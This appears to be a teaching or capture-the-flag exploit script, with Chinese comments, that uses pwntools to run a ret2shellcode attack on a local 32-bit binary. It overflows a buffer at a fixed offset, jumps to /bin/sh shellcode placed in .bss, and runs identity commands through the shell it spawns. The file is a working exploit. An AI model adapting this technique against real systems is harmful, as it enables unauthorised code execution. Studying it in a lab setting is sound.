#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2shellcode 演示脚本：写 shellcode 到 buf2，跳过去执行，输出干净。"""
from pwn import *
import os

context(arch='i386', os='linux', log_level='error')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2shellcode')
BUF2 = 0x0804a080
OFFSET = 0x6c + 4


def main():
    shellcode = asm(shellcraft.sh())
    print(f'[*] shellcode length = {len(shellcode)}')

    payload = shellcode.ljust(OFFSET, b'A') + p32(BUF2)

    # Ubuntu 24.04 不再自动启用 READ_IMPLIES_EXEC，.bss 是 rw-p；
    # setarch i386 -X 打开该 personality，等价于老内核下 .bss 为 rwxp。
    sh = process(['setarch', 'i386', '-X', BIN])
    sh.sendline(payload)
    sh.recvuntil(b'bye bye ~')
    sh.sendline(b'echo; echo "uid=$(id -u)($(id -un))"; whoami; uname -m; echo __PWNED__')
    out = sh.recvrepeat(2)
    print(out.decode(errors='replace'))
    sh.close()


if __name__ == '__main__':
    main()
